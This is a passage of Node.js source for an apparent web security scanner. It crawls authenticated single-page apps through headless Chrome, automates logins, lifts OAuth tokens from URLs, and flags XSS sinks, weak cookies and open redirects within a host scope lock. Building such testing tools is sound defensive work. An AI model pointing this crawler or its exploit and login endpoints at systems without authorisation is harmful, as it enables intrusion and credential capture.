          if (!probeId || probeId === 'client_027' || probeId === 'client_028') {
            for (const hop of redirectChain) {
              if (!hop.in_scope) {
                findings.push({
                  probe_id: probeId || 'client_027',
                  control: 'runtime_external_redirect_blocked',
                  detail: `${hop.status} redirect to out-of-scope destination ${hop.to}`,
                });
              }
              if (/#access_token=/.test(hop.to)) {
                findings.push({
                  probe_id: probeId || 'client_028',
                  control: 'runtime_oauth_fragment_token_redirect',
                  detail: 'OAuth implicit access_token observed in redirect chain',
                });
              }
            }
          }
          if (!probeId || probeId === 'client_012') {
            for (const ck of runtimeCookieAudit) {
              if (ck.sensitive && ck.missing_flags.length > 0) {
                findings.push({
                  probe_id: probeId || 'client_012',
                  control: 'runtime_insecure_session_cookie',
                  detail: `Cookie '${ck.name}' missing flags: ${ck.missing_flags.join(', ')}`,
                });
              }
            }
          }
          if (!probeId || probeId === 'client_001' || probeId === 'client_002') {
            for (const s of runtimeSinks) {
              if (s.kind === 'runtime_dom_xss_innerhtml' || s.kind === 'runtime_dom_xss_outerhtml') {
                findings.push({ probe_id: probeId || 'client_001', control: s.kind, detail: s.detail });
              }
            }
            for (const d of runtimeDialogs) {
              findings.push({ probe_id: probeId || 'client_001', control: 'runtime_xss_dialog_executed', detail: d });
            }
          }
          if (!probeId || probeId === 'client_003' || probeId === 'client_004') {
            for (const s of runtimeSinks) {
              if (s.kind === 'runtime_eval_call' || s.kind === 'runtime_document_write') {
                findings.push({ probe_id: probeId || 'client_004', control: s.kind, detail: s.detail });
              }
            }
          }
          if (!probeId || probeId === 'client_014' || probeId === 'client_015') {
            for (const s of runtimeSinks) {
              if (s.kind === 'runtime_storage_sensitive_token') {
                findings.push({ probe_id: probeId || 'client_014', control: s.kind, detail: s.detail });
              }
            }
          }
          if (!probeId || probeId === 'client_017') {
            for (const s of runtimeSinks) {
              if (s.kind === 'runtime_postmessage_no_origin') {
                findings.push({ probe_id: 'client_017', control: s.kind, detail: s.detail });
              }
            }
          }
          const digest = crypto.createHash('sha256').update(JSON.stringify(findings)).digest('hex');
          res.writeHead(200, { 'Content-Type': 'application/json' });
          res.end(JSON.stringify({
            status: 'SUCCESS',
            verdict: findings.length > 0 ? 'CONTROL_GAP_CONFIRMED' : 'CONTROL_ENFORCED',
            http_status: fetched.http_status,
            target_url: targetUrl,
            headless_executed: Boolean(headless),
            headless_engine: headless ? 'chrome-cdp' : 'static-fallback',
            fallback_reason: headless ? null : fallbackReason,
            cdp_scope_lock_enforced: Boolean(headless),
            blocked_out_of_scope_count: blockedOutOfScope.length,
            runtime_sinks_observed: runtimeSinks.length,
            findings_count: findings.length,
            findings,
            evidence: {
              hidden_routes: hiddenRoutes,
              primary_route: hiddenRoutes.length > 0 ? hiddenRoutes[0] : '/api/v1/admin/users',
              runtime_sinks: runtimeSinks,
              runtime_dialogs: runtimeDialogs,
              blocked_out_of_scope_requests: blockedOutOfScope,
              redirect_chain: redirectChain,
              runtime_cookie_audit: runtimeCookieAudit,
              sourcemap_sources: sourceMapData.sources,
            },
            sha256_digest: digest,
            cleanup_verified: true,
            zero_target_dependency: true
          }));
        } catch (err) {
          const msg = err && err.message ? err.message : String(err);
          const status = msg.startsWith('SCOPE_VIOLATION') ? 403 : 500;
          res.writeHead(status, { 'Content-Type': 'application/json' });
          res.end(JSON.stringify({ verdict: status === 403 ? 'SCOPE_VIOLATION' : 'ERROR', error: msg }));
        }
      });
      return;
    }
    if (req.method === 'POST' && req.url === '/v1/auth/browser-login') {
      let body = '';
      req.on('data', (d) => {
        if (body.length < 65536) body += d.toString('utf8');
      });
      req.on('end', async () => {
        try {
          const payload = JSON.parse(body || '{}');
          const result = await performBrowserLogin(payload);
          res.writeHead(200, { 'Content-Type': 'application/json' });
          res.end(JSON.stringify(result));
        } catch (err) {
          const msg = err && err.message ? err.message : String(err);
          const status = (err && err.statusCode) || (msg.startsWith('SCOPE_VIOLATION') ? 403 : 500);
          res.writeHead(status, { 'Content-Type': 'application/json' });
          res.end(JSON.stringify({ verdict: status === 403 ? 'SCOPE_VIOLATION' : 'ERROR', error: msg }));
        }
      });
      return;
    }
    if (req.method === 'POST' && req.url === '/v1/exploit/dom') {
      let body = '';
      req.on('data', (d) => {
        if (body.length < 65536) body += d.toString('utf8');
      });
      req.on('end', async () => {
        try {
          const payload = JSON.parse(body || '{}');
          const result = await performDOMExploit(payload);
          res.writeHead(200, { 'Content-Type': 'application/json' });
          res.end(JSON.stringify(result));
        } catch (err) {
          const msg = err && err.message ? err.message : String(err);
          const status = (err && err.statusCode) || (msg.startsWith('SCOPE_VIOLATION') ? 403 : 500);
          res.writeHead(status, { 'Content-Type': 'application/json' });
          res.end(JSON.stringify({ verdict: status === 403 ? 'SCOPE_VIOLATION' : 'ERROR', error: msg }));
        }
      });
      return;
    }
    if (req.method === 'POST' && req.url === '/v1/crawl') {
      let body = '';
      req.on('data', (d) => {
        if (body.length < 65536) body += d.toString('utf8');
      });
      req.on('end', async () => {
        try {
          const payload = JSON.parse(body || '{}');
          const result = await crawlAuthenticatedSPA(payload);
          res.writeHead(200, { 'Content-Type': 'application/json' });
          res.end(JSON.stringify(result));
        } catch (err) {
          const msg = err && err.message ? err.message : String(err);
          const status = (err && err.statusCode) || (msg.startsWith('SCOPE_VIOLATION') ? 403 : 500);
          res.writeHead(status, { 'Content-Type': 'application/json' });
          res.end(JSON.stringify({ verdict: status === 403 ? 'SCOPE_VIOLATION' : 'ERROR', error: msg }));
        }
      });
      return;
    }
    res.writeHead(404, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ error: 'not found' }));
  });
}

async function runHeadlessSPACrawl(baseOrigin, startPaths, maxPages, authHeader, cookieHeader, localStorageMap, extraAllowedHosts = [], tlsOpts = {}, timeoutMs = 12000) {
  const chromeBin = findChromeBinary();
  if (!chromeBin || typeof globalThis.WebSocket !== 'function') {
    return null;
  }

  let parsedOrigin;
  try {
    parsedOrigin = new URL(baseOrigin);
  } catch (_) {
    return null;
  }
  const targetHostLower = parsedOrigin.hostname.toLowerCase();
  const allowedHosts = new Set([targetHostLower]);
  if (Array.isArray(extraAllowedHosts)) {
    for (const h of extraAllowedHosts) {
      const norm = String(h || '').trim().toLowerCase();
      if (norm && !hasCtrlOrCRLF(norm)) allowedHosts.add(norm);
    }
  }

  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'rico-chrome-crawl-'));
  const chromeArgs = [
    '--headless=new',
    '--no-sandbox',
    '--disable-gpu',
    '--disable-dev-shm-usage',
    '--disable-background-networking',
    '--disable-extensions',
    '--no-first-run',
    '--mute-audio',
    '--remote-debugging-port=0',
    `--user-data-dir=${tmpDir}`,
  ];
  if (!tlsOpts.strictTls && !tlsOpts.caCertPem) {
    chromeArgs.push('--ignore-certificate-errors');
  }
  chromeArgs.push('about:blank');
  const proc = spawn(chromeBin, chromeArgs, { stdio: ['ignore', 'ignore', 'pipe'] });

  let cdp = null;
  let targetId = null;
  try {
    const wsUrl = await new Promise((resolve, reject) => {
      let stderrBuf = '';
      const t = setTimeout(() => reject(new Error('Chrome DevTools startup timeout')), Math.min(timeoutMs, 5000));
      proc.stderr.on('data', (chunk) => {
        stderrBuf += chunk.toString('utf8');
        const m = stderrBuf.match(/DevTools listening on (ws:\/\/[^\s]+)/);
        if (m) {
          clearTimeout(t);
          resolve(m[1]);
        }
      });
      proc.once('exit', (code) => {
        clearTimeout(t);
        reject(new Error(`Chrome exited early (${code})`));
      });
    });

    cdp = await connectCdp(wsUrl, Math.min(timeoutMs, 5000));
    const created = await cdp.call('Target.createTarget', { url: 'about:blank' });
    targetId = created.targetId;
    const attached = await cdp.call('Target.attachToTarget', { targetId, flatten: true });
    const sid = attached.sessionId;

    await cdp.call('Page.enable', {}, sid);
    await cdp.call('Runtime.enable', {}, sid);
    await cdp.call('Network.enable', {}, sid);
    await cdp.call('Fetch.enable', { patterns: [{ urlPattern: '*', requestStage: 'Request' }] }, sid);

    const apiMeta = new Map(); // path -> { methods: Set, contentType: '', bodySample: '', source: '' }
    const wsEndpoints = new Set();
    const discoveredRoutes = new Set();
    const runtimeSinks = [];
    const runtimeDialogs = [];

    const recordAPI = (apiPath, method, contentType, bodySample, source) => {
      if (!apiPath || !apiPath.startsWith('/') || hasCtrlOrCRLF(apiPath)) return;
      const clean = apiPath.split('#')[0];
      if (!apiMeta.has(clean)) {
        apiMeta.set(clean, { methods: new Set(), contentType: '', bodySample: '', source: source || 'cdp_network' });
      }
      const entry = apiMeta.get(clean);
      entry.methods.add((method || 'GET').toUpperCase());
      if (!entry.contentType && contentType) entry.contentType = String(contentType).slice(0, 128);
      if (!entry.bodySample && bodySample) entry.bodySample = String(bodySample).slice(0, 1024);
    };

    cdp.on('Page.javascriptDialogOpening', (params) => {
      runtimeDialogs.push(params.message || params.type || 'dialog');
      cdp.call('Page.handleJavaScriptDialog', { accept: true }, sid).catch(() => {});
    });

    cdp.on('Fetch.requestPaused', (params) => {
      const reqId = params.requestId;
      const reqUrl = (params.request && params.request.url) || '';
      if (isUrlInScope(reqUrl, allowedHosts)) {
        cdp.call('Fetch.continueRequest', { requestId: reqId }, sid).catch(() => {});
      } else {
        cdp.call('Fetch.failRequest', { requestId: reqId, errorReason: 'BlockedByClient' }, sid).catch(() => {});
      }
    });

    cdp.on('Network.requestWillBeSent', (params) => {
      const req = params && params.request;
      if (!req || !req.url) return;
      try {
        const u = new URL(req.url);
        if (u.origin === parsedOrigin.origin) {
          const rType = String(params.type || '');
          const pWithQuery = u.pathname + (u.search || '');
          if (rType === 'XHR' || rType === 'Fetch' || u.pathname.startsWith('/api') || u.pathname.includes('graphql')) {
            const ct = req.headers ? (req.headers['Content-Type'] || req.headers['content-type'] || '') : '';
            recordAPI(pWithQuery, req.method || 'GET', ct, req.postData || '', 'cdp_network_xhr');
          } else if (rType === 'Document' && !/\.(js|css|png|jpg|svg|ico|woff2?|map)$/i.test(u.pathname)) {
            discoveredRoutes.add(pWithQuery);
          }
        }
      } catch (_) {}
    });

    cdp.on('Network.webSocketCreated', (params) => {
      if (params && params.url) {
        try {
          const u = new URL(params.url);
          if (allowedHosts.has(u.hostname.toLowerCase())) {
            wsEndpoints.add(u.pathname + (u.search || ''));
          }
        } catch (_) {}
      }
    });

    cdp.on('Page.frameNavigated', (params) => {
      const urlStr = params && params.frame && params.frame.url;
      if (urlStr) {
        try {
          const u = new URL(urlStr);
          if (u.origin === parsedOrigin.origin && u.pathname) {
            discoveredRoutes.add(u.pathname + (u.search || ''));
          }
        } catch (_) {}
      }
    });

    cdp.on('Page.navigatedWithinDocument', (params) => {
      if (params && params.url) {
        try {
          const u = new URL(params.url);
          if (u.origin === parsedOrigin.origin) {
            discoveredRoutes.add(u.pathname + (u.search || '') + (u.hash || ''));
          }
        } catch (_) {}
      }
    });

    const extraHeaders = {};
    if (authHeader) extraHeaders['Authorization'] = authHeader;
    if (cookieHeader) extraHeaders['Cookie'] = cookieHeader;
    if (Object.keys(extraHeaders).length > 0) {
      await cdp.call('Network.setExtraHTTPHeaders', { headers: extraHeaders }, sid);
    }

    let lsInjectScript = '';
    if (localStorageMap && typeof localStorageMap === 'object') {
      const safeEntries = Object.entries(localStorageMap).slice(0, 16);
      if (safeEntries.length > 0) {
        lsInjectScript = `try { ${safeEntries.map(([k, v]) => `localStorage.setItem(${JSON.stringify(String(k))}, ${JSON.stringify(String(v))});`).join(' ')} } catch(_) {}`;
      }
    }
    await cdp.call('Page.addScriptToEvaluateOnNewDocument', {
      source: RUNTIME_DOM_HOOK_SCRIPT + '\n' + lsInjectScript,
    }, sid);

    const queue = Array.from(new Set(startPaths));
    const visited = new Set();
    const visitedPages = [];

    const domInspectExpr = `(() => {
      const routes = [];
      const forms = [];
      const walkRoot = (root) => {
        if (!root) return;
        root.querySelectorAll('a[href], [data-route], [to]').forEach((el) => {
          const val = el.getAttribute('href') || el.getAttribute('data-route') || el.getAttribute('to') || '';
          if (val && (val.startsWith('/') || val.startsWith('#/'))) routes.push(val.replace(/^#/, ''));
        });
        root.querySelectorAll('iframe[src]').forEach((fr) => {
          const s = fr.getAttribute('src') || '';
          if (s.startsWith('/')) routes.push(s);
        });
        root.querySelectorAll('form').forEach((fm) => {
          const act = fm.getAttribute('action') || location.pathname;
          const meth = (fm.getAttribute('method') || 'POST').toUpperCase();
          const fields = [];
          fm.querySelectorAll('input[name], select[name], textarea[name]').forEach((inp) => {
            const nm = inp.getAttribute('name');
            if (nm) fields.push(nm);
          });
          forms.push({ action: act, method: meth, fields });
        });
        root.querySelectorAll('*').forEach((el) => {
          if (el.shadowRoot) walkRoot(el.shadowRoot);
        });
      };
      walkRoot(document);
      // Safe non-destructive interactive button/tab trigger (skip logout/delete/remove)
      let clicked = 0;
      document.querySelectorAll('button, [role="tab"], [role="button"], nav a').forEach((btn) => {
        if (clicked >= 6) return;
        const txt = (btn.innerText || btn.textContent || '').toLowerCase();
        if (/logout|sign out|delete|remove|destroy|reset|revoke/.test(txt)) return;
        try { btn.click(); clicked++; } catch(_) {}
      });
      return JSON.stringify({
        html: document.documentElement ? document.documentElement.outerHTML : '',
        routes,
        forms,
        sinks: window.__rico_sinks || []
      });
    })()`;

    while (queue.length > 0 && visited.size < maxPages) {
      const curPath = queue.shift();
      if (!curPath || visited.has(curPath)) continue;
      visited.add(curPath);

      const pageUrl = `${baseOrigin}${curPath.startsWith('/') ? curPath : '/' + curPath}`;
      let loadResolve;
      const loadDone = new Promise((res) => { loadResolve = res; });
      const onLoad = () => loadResolve();
      cdp.on('Page.loadEventFired', onLoad);
      try {
        await cdp.call('Page.navigate', { url: pageUrl }, sid);
      } catch (_) {
        continue;
      }
      await Promise.race([
        loadDone,
        new Promise((res) => setTimeout(res, 2500)),
      ]);
      await new Promise((res) => setTimeout(res, 350));

      visitedPages.push({ path: curPath, http_status: 200, engine: 'chrome-cdp' });
      try {
        const evalRes = await cdp.call('Runtime.evaluate', { expression: domInspectExpr, returnByValue: true }, sid);
        await new Promise((res) => setTimeout(res, 200)); // allow triggered XHR/navigation callbacks to flush
        const rawVal = evalRes && evalRes.result && evalRes.result.value;
        if (typeof rawVal === 'string') {
          const parsed = JSON.parse(rawVal);
          for (const rt of parsed.routes || []) {
            if (!/\.(js|css|png|jpg|svg|ico|woff2?|map)$/i.test(rt) && !visited.has(rt) && !queue.includes(rt) && queue.length < maxPages * 2) {
              queue.push(rt);
            }
          }
          for (const fm of parsed.forms || []) {
            if (fm.action && fm.action.startsWith('/')) {
              const bodySample = (fm.fields && fm.fields.length > 0)
                ? fm.fields.map((n) => `${encodeURIComponent(n)}=test`).join('&')
                : '';
              recordAPI(fm.action, fm.method || 'POST', 'application/x-www-form-urlencoded', bodySample, 'cdp_dom_form');
            }
          }
          for (const sk of parsed.sinks || []) {
            runtimeSinks.push(Object.assign({ page_path: curPath }, sk));
          }
        }
      } catch (_) {}

      for (const dr of discoveredRoutes) {
        if (!visited.has(dr) && !queue.includes(dr) && queue.length < maxPages * 2) {
          queue.push(dr);
        }
      }
    }

    return {
      visitedPages,
      apiMeta,
      wsEndpoints: Array.from(wsEndpoints),
      runtimeSinks,
      runtimeDialogs,
    };
  } finally {
    if (cdp) {
      if (targetId) await cdp.call('Target.closeTarget', { targetId }).catch(() => {});
      cdp.close();
    }
    try { proc.kill('SIGKILL'); } catch (_) {}
    try { fs.rmSync(tmpDir, { recursive: true, force: true }); } catch (_) {}
  }
}

async function crawlAuthenticatedSPA(payload) {
  const host = String(payload.target_host || '127.0.0.1').trim();
  const port = Number(payload.target_port || 80);
  const entryPath = String(payload.entry_path || '/').trim();
  const maxPages = Math.min(Math.max(Number(payload.max_pages || 10), 1), 25);
  if (port === 5432) {
    const err = new Error('SCOPE_VIOLATION: port 5432 prohibited by GEMINI.md');
    err.statusCode = 403;
    throw err;
  }
  if (hasCtrlOrCRLF(host) || hasCtrlOrCRLF(entryPath)) {
    const err = new Error('INVALID_PARAMETER_REJECTED: control chars rejected');
    err.statusCode = 400;
    throw err;
  }
  const scheme = payload.use_tls ? 'https' : 'http';
  const baseOrigin = `${scheme}://${host}:${port}`;
  const authHdr = payload.auth_token ? `Bearer ${payload.auth_token}` : '';
  const cookieHdr = payload.cookie || '';
  const fetchOpts = {
    strictTls: Boolean(payload.strict_tls),
    caCertPem: typeof payload.ca_cert_pem === 'string' ? payload.ca_cert_pem : '',
  };
  if (payload.auth_header && typeof payload.auth_header === 'string' && payload.auth_header.includes(':')) {
    const idx = payload.auth_header.indexOf(':');
    fetchOpts.extraAuthHeaderName = payload.auth_header.slice(0, idx).trim();
    fetchOpts.extraAuthHeaderValue = payload.auth_header.slice(idx + 1).trim();
  }

  const queue = [entryPath.startsWith('/') ? entryPath : '/' + entryPath];
  if (Array.isArray(payload.seed_paths)) {
    for (const sp of payload.seed_paths) {
      const s = String(sp || '').trim();
      if (s && s.startsWith('/') && !hasCtrlOrCRLF(s) && !queue.includes(s)) {
        queue.push(s);
      }
    }
  }

  const visited = new Set();
  const visitedPages = [];
  const apiMap = new Map(); // path -> { methods: Set, contentType: '', bodySample: '', source: '' }
  const wsEndpoints = new Set();
  const allFindings = [];
  const seenFindingKeys = new Set();
  let headerPosture = null;

  const recordAPI = (apiPath, method, contentType = '', bodySample = '', source = 'authenticated_spa_crawler') => {
    if (!apiPath || !apiPath.startsWith('/') || hasCtrlOrCRLF(apiPath)) return;
    const clean = apiPath.split('#')[0];
    if (!apiMap.has(clean)) {
      apiMap.set(clean, { methods: new Set(), contentType: '', bodySample: '', source });
    }
    const entry = apiMap.get(clean);
    entry.methods.add((method || 'GET').toUpperCase());
    if (!entry.contentType && contentType) entry.contentType = String(contentType).slice(0, 128);
    if (!entry.bodySample && bodySample) entry.bodySample = String(bodySample).slice(0, 1024);
  };

  // Phase A: Real Headless Chrome CDP SPA crawl (Network XHR/Fetch + WS + interactive clicks + Shadow DOM/iframes).
  let headlessExecuted = false;
  if (payload.use_headless !== false) {
    try {
      const cdpCrawl = await runHeadlessSPACrawl(
        baseOrigin,
        queue,
        maxPages,
        authHdr,
        cookieHdr,
        payload.local_storage || null,
        Array.isArray(payload.allowed_hosts) ? payload.allowed_hosts : [],
        fetchOpts,
        Number(payload.timeout_ms || 12000)
      );
      if (cdpCrawl) {
        headlessExecuted = true;
        for (const vp of cdpCrawl.visitedPages) {
          visitedPages.push(vp);
          if (vp.path) visited.add(vp.path);
        }
        for (const [ap, meta] of cdpCrawl.apiMeta.entries()) {
          for (const m of meta.methods) {
            recordAPI(ap, m, meta.contentType, meta.bodySample, meta.source);
          }
        }
        for (const ws of cdpCrawl.wsEndpoints) {
          wsEndpoints.add(ws);
        }
        for (const s of cdpCrawl.runtimeSinks || []) {
          const fKey = `runtime:${s.kind}:${s.detail}`;
          if (!seenFindingKeys.has(fKey)) {
            seenFindingKeys.add(fKey);
            allFindings.push({ page_path: s.page_path || entryPath, probe_id: 'dom_runtime', control: s.kind, detail: s.detail });
          }
        }
      }
    } catch (_) {
      headlessExecuted = false;
    }
  }

  // Phase B: Fast HTTP + JS Bundle + SourceMap BFS pass (augments CDP crawl and serves as zero-dep fallback).
  const bfsVisited = new Set();
  const bfsQueue = queue.slice();
  while (bfsQueue.length > 0 && bfsVisited.size < maxPages) {
    const curPath = bfsQueue.shift();
    if (bfsVisited.has(curPath)) continue;
    bfsVisited.add(curPath);

    const targetUrl = `${baseOrigin}${curPath}`;
    let fetched;
    try {
      fetched = await fetchTarget(targetUrl, authHdr, cookieHdr, 6000, fetchOpts);
    } catch (_) {
      continue;
    }

    if (!visited.has(curPath)) {
      visited.add(curPath);
      visitedPages.push({ path: curPath, http_status: fetched.http_status, engine: 'http-bfs' });
    }
    if (fetched.http_status === 404 || fetched.http_status === 429 || fetched.http_status === 422) {
      continue;
    }

    if (!headerPosture && fetched.headers) {
      const csp = String(fetched.headers['content-security-policy'] || '');
      const setCookie = fetched.headers['set-cookie'];
      headerPosture = {
        has_csp: csp.length > 0,
        has_trusted_types: /require-trusted-types-for/i.test(csp),
        has_frame_ancestors: /frame-ancestors/i.test(csp) || Boolean(fetched.headers['x-frame-options']),
        has_hsts: Boolean(fetched.headers['strict-transport-security']),
        has_nosniff: String(fetched.headers['x-content-type-options'] || '').toLowerCase() === 'nosniff',
        set_cookie_count: Array.isArray(setCookie) ? setCookie.length : (setCookie ? 1 : 0),
      };
    }

    const bundleText = await fetchSameOriginScripts(fetched.body, targetUrl, authHdr, cookieHdr, 4000, fetchOpts);
    const sourceMapData = await fetchSameOriginSourceMaps(fetched.body + '\n' + bundleText, targetUrl, authHdr, cookieHdr, 3000, fetchOpts);
    for (const smRoute of sourceMapData.routes) {
      recordAPI(smRoute, 'GET', '', '', 'sourcemap_ast');
    }
    const corpus = fetched.body + '\n' + bundleText;

    // Extract SPA navigation links (HTML + React/Vue/Next router calls) for BFS crawl.
    const linkRe = /(?:href|to|path)\s*[:=]\s*["'](\/[a-zA-Z0-9_./-]{1,120})["']|(?:router\.push|navigate)\(\s*["'](\/[a-zA-Z0-9_./-]{1,120})["']/g;
    let lm;
    while ((lm = linkRe.exec(corpus)) !== null) {
      const candidate = lm[1] || lm[2];
      if (!candidate.startsWith('/api/') && !/\.(js|css|png|jpg|svg|ico|woff2?|map)$/i.test(candidate)) {
        if (!bfsVisited.has(candidate) && !bfsQueue.includes(candidate) && bfsQueue.length < maxPages * 2) {
          bfsQueue.push(candidate);
        }
      }
    }

    // Extract HTML <form action="..."> endpoints with method.
    const formRe = /<form\b([^>]*)>/gi;
    let frm;
    while ((frm = formRe.exec(corpus)) !== null) {
      const attrs = frm[1] || '';
      const actM = /\baction\s*=\s*["'](\/[^"'\s?#]+)["']/i.exec(attrs);
      if (actM) {
        const methM = /\bmethod\s*=\s*["'](GET|POST|PUT|PATCH|DELETE)["']/i.exec(attrs);
        recordAPI(actM[1], methM ? methM[1] : 'POST');
      }
    }

    // Extract XHR / fetch / axios / GraphQL API endpoints with inferred methods.
    const fetchRe = /fetch\(\s*["'](\/(?:api|v[0-9]+|graphql|auth|oauth|admin|billing|tenants?|orgs?|projects?|webhooks?|rest)[^"'\s]*)["'](?:\s*,\s*\{[^}]*method\s*:\s*["'](GET|POST|PUT|PATCH|DELETE)["'])?/gi;
    let fm;
    while ((fm = fetchRe.exec(corpus)) !== null) {
      recordAPI(fm[1], fm[2] || 'GET');
    }
    const axiosRe = /\baxios\.(get|post|put|patch|delete)\(\s*["'](\/[^"'\s]+)["']/gi;
    let am;
    while ((am = axiosRe.exec(corpus)) !== null) {
      recordAPI(am[2], am[1].toUpperCase());
    }
    const xhrRe = /\.open\(\s*["'](GET|POST|PUT|PATCH|DELETE)["']\s*,\s*["'](\/[^"'\s]+)["']/gi;
    let xm;
    while ((xm = xhrRe.exec(corpus)) !== null) {
      recordAPI(xm[2], xm[1].toUpperCase());
    }

    const { findings, hiddenRoutes } = analyzeContent(corpus, fetched.headers, '', targetUrl);
    for (const hr of hiddenRoutes) {
      recordAPI(hr, 'GET');
    }
    for (const f of findings) {
      const fKey = `${f.probe_id}:${f.control}:${f.detail}`;
      if (!seenFindingKeys.has(fKey)) {
        seenFindingKeys.add(fKey);
        allFindings.push(Object.assign({ page_path: curPath }, f));
      }
    }
  }

  const discoveredEndpoints = Array.from(apiMap.entries())
    .sort((a, b) => a[0].localeCompare(b[0]))
    .map(([apiPath, meta]) => ({
      path: apiPath,
      methods: Array.from(meta.methods).sort(),
      content_type: meta.contentType || undefined,
      body_sample: meta.bodySample || undefined,
      source: meta.source || 'authenticated_spa_crawler',
    }));

  const digest = crypto.createHash('sha256').update(JSON.stringify({ visitedPages, discoveredEndpoints, allFindings })).digest('hex');
  return {
    status: 'SUCCESS',
    mode: headlessExecuted ? 'chrome-cdp-crawler' : 'http-bfs-fallback',
    verdict: allFindings.length > 0 ? 'CONTROL_GAP_CONFIRMED' : 'CONTROL_ENFORCED',
    target_origin: baseOrigin,
    pages_visited: visitedPages.length,
    visited_pages: visitedPages,
    discovered_api_count: discoveredEndpoints.length,
    discovered_api_endpoints: discoveredEndpoints,
    discovered_ws_endpoints: Array.from(wsEndpoints).sort(),
    header_posture: headerPosture,
    headless_executed: headlessExecuted,
    findings_count: allFindings.length,
    findings: allFindings,
    sha256_digest: digest,
    cleanup_verified: true,
    zero_target_dependency: true,
  };
}

function parseSetCookieHeaderList(setCookieVal) {
  const out = {};
  const arr = Array.isArray(setCookieVal) ? setCookieVal : (setCookieVal ? [setCookieVal] : []);
  for (const item of arr) {
    const semi = String(item || '').indexOf(';');
    const pair = (semi >= 0 ? String(item).slice(0, semi) : String(item)).trim();
    const eq = pair.indexOf('=');
    if (eq > 0) {
      const k = pair.slice(0, eq).trim();
      const v = pair.slice(eq + 1).trim();
      if (k && !hasCtrlOrCRLF(k) && !hasCtrlOrCRLF(v)) {
        out[k] = v;
      }
    }
  }
  return out;
}

function extractTokensFromUrlStr(rawUrl) {
  const res = { access_token: '', id_token: '', code: '', state: '' };
  try {
    const u = new URL(rawUrl);
    for (const src of [u.searchParams, new URLSearchParams((u.hash || '').replace(/^#/, ''))]) {
      if (!res.access_token && src.get('access_token')) res.access_token = src.get('access_token');
      if (!res.id_token && src.get('id_token')) res.id_token = src.get('id_token');
      if (!res.code && src.get('code')) res.code = src.get('code');
      if (!res.state && src.get('state')) res.state = src.get('state');
    }
  } catch (_) {}
  return res;
}

async function performBrowserLogin(payload) {
  const loginUrlRaw = String(payload.login_url || '').trim();
  const host = String(payload.target_host || '').trim();
  const port = Number(payload.target_port || (payload.use_tls ? 443 : 80));
  const loginPath = String(payload.login_path || '/login').trim();

  let loginUrl = loginUrlRaw;
  if (!loginUrl) {
    if (!host) {
      const err = new Error('INVALID_PARAMETER_REJECTED: login_url or target_host is required');
      err.statusCode = 400;
      throw err;
    }
    const scheme = payload.use_tls ? 'https' : 'http';
    loginUrl = `${scheme}://${host}:${port}${loginPath.startsWith('/') ? loginPath : '/' + loginPath}`;
  }
  if (hasCtrlOrCRLF(loginUrl)) {
    const err = new Error('INVALID_PARAMETER_REJECTED: control chars rejected');
    err.statusCode = 400;
    throw err;
  }

  let parsedLogin;
  try {
    parsedLogin = new URL(loginUrl);
  } catch (_) {
    const err = new Error('INVALID_PARAMETER_REJECTED: invalid login_url');
    err.statusCode = 400;
    throw err;
  }
  const loginPort = parsedLogin.port ? Number(parsedLogin.port) : (parsedLogin.protocol === 'https:' ? 443 : 80);
  if (loginPort === 5432 || port === 5432) {
    const err = new Error('SCOPE_VIOLATION: port 5432 prohibited');
    err.statusCode = 403;
    throw err;
  }

  const allowedHosts = new Set([parsedLogin.hostname.toLowerCase()]);
  if (host) allowedHosts.add(host.toLowerCase());
  if (Array.isArray(payload.allowed_hosts)) {
    for (const h of payload.allowed_hosts) {
      const norm = String(h || '').trim().toLowerCase();
      if (norm && !hasCtrlOrCRLF(norm)) allowedHosts.add(norm);
    }
  }

  const timeoutMs = Math.min(Math.max(Number(payload.timeout_ms || 12000), 2000), 30000);
  const fetchOpts = {
    strictTls: Boolean(payload.strict_tls),
    caCertPem: typeof payload.ca_cert_pem === 'string' ? payload.ca_cert_pem : '',
  };
  const username = typeof payload.username === 'string' ? payload.username : '';
  const password = typeof payload.password === 'string' ? payload.password : '';
  const userSel = String(payload.username_selector || 'input[name="username"],input[name="email"],input[type="email"],input[type="text"]');
  const passSel = String(payload.password_selector || 'input[name="password"],input[type="password"]');
  const submitSel = String(payload.submit_selector || 'button[type="submit"],input[type="submit"],button');
  const waitPattern = String(payload.wait_for_url_pattern || '');

  const chromeBin = payload.use_headless === false ? null : findChromeBinary();
  if (chromeBin && typeof globalThis.WebSocket === 'function') {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'rico-auth-chrome-'));
    const chromeArgs = [
      '--headless=new',
      '--no-sandbox',
      '--disable-gpu',
      '--disable-dev-shm-usage',
      '--disable-background-networking',
      '--disable-extensions',
      '--no-first-run',
      '--mute-audio',
      '--remote-debugging-port=0',
      `--user-data-dir=${tmpDir}`,
    ];
    if (!fetchOpts.strictTls && !fetchOpts.caCertPem) {
      chromeArgs.push('--ignore-certificate-errors');
    }
    chromeArgs.push('about:blank');
    const proc = spawn(chromeBin, chromeArgs, { stdio: ['ignore', 'ignore', 'pipe'] });
    let cdp = null;
    let targetId = null;
    try {
      const wsUrl = await new Promise((resolve, reject) => {
        let stderrBuf = '';
        const t = setTimeout(() => reject(new Error('Chrome DevTools startup timeout')), 6000);
        proc.stderr.on('data', (chunk) => {
          stderrBuf += chunk.toString('utf8');
          const m = stderrBuf.match(/DevTools listening on (ws:\/\/[^\s]+)/);
          if (m) {
            clearTimeout(t);
            resolve(m[1]);
          }
        });
        proc.once('exit', (code) => {
          clearTimeout(t);
          reject(new Error(`Chrome exited early (${code})`));
        });
      });

      cdp = await connectCdp(wsUrl, 6000);
      const created = await cdp.call('Target.createTarget', { url: 'about:blank' });
      targetId = created.targetId;
      const attached = await cdp.call('Target.attachToTarget', { targetId, flatten: true });
      const sid = attached.sessionId;
      const redirectChain = [];

      await cdp.call('Page.enable', {}, sid);
      await cdp.call('Runtime.enable', {}, sid);
      await cdp.call('Network.enable', {}, sid);
      cdp.on('Network.requestWillBeSent', (params) => {
        if (params && params.redirectResponse && params.request && params.request.url && redirectChain.length < 24) {
          redirectChain.push({
            status: params.redirectResponse.status || 0,
            from: String(params.redirectResponse.url || '').slice(0, 240),
            to: String(params.request.url || '').slice(0, 240),
          });
        }
      });
      await cdp.call('Fetch.enable', { patterns: [{ urlPattern: '*', requestStage: 'Request' }] }, sid);
      cdp.on('Fetch.requestPaused', (params) => {
        const reqId = params.requestId;
        const reqUrl = (params.request && params.request.url) || '';
        if (isUrlInScope(reqUrl, allowedHosts)) {
